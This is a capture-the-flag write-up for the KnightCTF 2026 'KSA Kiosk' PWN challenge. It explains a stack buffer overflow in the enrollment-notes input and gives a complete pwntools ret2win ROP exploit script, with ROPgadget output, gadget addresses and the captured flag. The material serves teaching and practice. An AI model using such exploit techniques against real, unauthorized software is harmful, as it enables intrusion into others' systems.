# KSA Kiosk - KnightCTF 2026 PWN Writeup

**Category:** PWN
**Challenge:** Knight Squad Academy Enrollment Kiosk
**Flag:** `KCTF{_We3Lc0ME_TO_Knight_Squad_Academy_}`

---

## TL;DR

Classic buffer overflow with a ret2win twist. Overflow the "enrollment notes" buffer, hijack program execution, and call a hidden function with a magic password to print the flag.

---

## First Look

We're given a binary called `ksa_kiosk` and a remote connection. Running it shows a simple menu:

```
====================================================
             Knight Squad Academy
           Enrollment Kiosk  (v2.1)
====================================================
Authorized personnel only. All actions are audited.

1) Register cadet
2) Enrollment status
3) Exit
>
```

Looks like some kind of enrollment system. Let's poke around.

---

## Recon - What Are We Working With?

First thing's first - let's check the binary's security features:

```bash
$ checksec --file=ksa_kiosk
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

This tells us:
- **No Stack Canary** - Buffer overflows won't be detected! This is our way in.
- **No PIE** - Addresses are fixed, so we can hardcode them in our exploit.
- **NX enabled** - Can't execute shellcode on the stack, but we can use ROP.
- **Full RELRO** - Can't overwrite GOT entries, but we don't need to.

---

## Reversing the Binary

Loading this bad boy into Binary Ninja and poking around, we find a few interesting things:

### The Menu Handler

Option 1 ("Register cadet") calls a function that:
1. Asks for your "Cadet name" - reads 32 bytes safely
2. Asks for "Enrollment notes" - reads **240 bytes** into a buffer that's only **112 bytes**

That's our overflow right there.

### The Secret Win Function

There's a juicy function at `0x4013ac` that does this:

```c
if (arg1 != 0x1337c0decafebeef) {
    puts("[SECURITY] Authorization failed.");
    exit(1);
}
FILE* fp = fopen("./flag.txt", "r");
fgets(buffer, 0x80, fp);
puts("[Registry] Clearance badge issued:");
puts(buffer);  // FLAG GETS PRINTED HERE!
```

So if we can call this function with `RDI = 0x1337c0decafebeef`, we get the flag. Classic ret2win with an argument check.

---

## The Vulnerability

In the registration function, here's what happens:

```c
// Cadet name - safe, only reads 32 bytes
read_line(0, name_buffer, 0x20);

// Enrollment notes - VULNERABLE!
// Reads 240 (0xf0) bytes into a 112-byte buffer
read(0, notes_buffer, 0xf0);
```

The `notes_buffer` is at `rbp-0x70` (112 bytes below the frame pointer). But we can write 240 bytes! That's way more than enough to smash the stack.

### Stack Layout

```
[notes_buffer]     <- rbp-0x70 (we write here)
[name_buffer]      <- rbp-0x30 (gets overwritten)
[saved RBP]        <- rbp
[return address]   <- rbp+8 (our target!)
```

**Offset to return address:** 0x70 + 8 = **120 bytes**

---

## Building the Exploit

We need to:
1. Fill 120 bytes of junk to reach the return address
2. Redirect execution to call the win function with the right argument

### Finding Gadgets

Since we can't just `call win_function(0x1337c0decafebeef)` directly, we use ROP (Return-Oriented Programming). We need a gadget to load our magic value into RDI (the first argument register in x86-64).

```bash
$ ROPgadget --binary ksa_kiosk | grep "pop rdi"
0x000000000040150b : pop rdi ; ret
```

We also need a simple `ret` gadget for stack alignment (x86-64 requires 16-byte alignment when calling functions):

```
0x000000000040101a : ret
```

### The ROP Chain

```
[120 bytes of padding]
[ret gadget]              <- fixes stack alignment
[pop rdi; ret]            <- pops next value into RDI
[0x1337c0decafebeef]      <- the magic password
[win function address]    <- where we want to go
```

---

## The Exploit Script

```python
#!/usr/bin/env python3
from pwn import *

# Gadgets and addresses
pop_rdi = 0x40150b
ret = 0x40101a
win_func = 0x4013ac
magic_value = 0x1337c0decafebeef

# Offset to return address
offset = 0x70 + 8  # 120 bytes

def exploit(io):
    # Select option 1: Register cadet
    io.sendlineafter(b'> ', b'1')

    # Send any name
    io.sendlineafter(b'> ', b'hacker')

    # Build the payload
    payload = b'A' * offset       # Padding
    payload += p64(ret)           # Stack alignment
    payload += p64(pop_rdi)       # pop rdi; ret
    payload += p64(magic_value)   # 0x1337c0decafebeef
    payload += p64(win_func)      # Call win function

    # Send payload as "enrollment notes"
    io.sendlineafter(b'> ', payload)

    # Get the flag!
    io.recvuntil(b'[Registry] Clearance badge issued:')
    print(io.recvline().decode())

if __name__ == '__main__':
    io = remote('66.228.49.41', 5000)
    exploit(io)
```

---

## Running It

```bash
$ python3 exploit.py
[+] Opening connection to 66.228.49.41 on port 5000: Done
FLAG: Your Flag : KCTF{_We3Lc0ME_TO_Knight_Squad_Academy_}
```

And we're in! Welcome to the Knight Squad Academy indeed.

---

## Key Takeaways

1. **Always check security mitigations** - No canary + No PIE = easy mode for buffer overflows
2. **Look for win functions** - Sometimes the binary has everything you need already built in
3. **ROP is your friend** - When you can't execute shellcode, chain existing code together
4. **Stack alignment matters** - x86-64 is picky about 16-byte alignment, add a `ret` gadget if needed

---

## Files

- `ksa_kiosk` - The vulnerable binary
- `exploit.py` - The exploit script

GG!
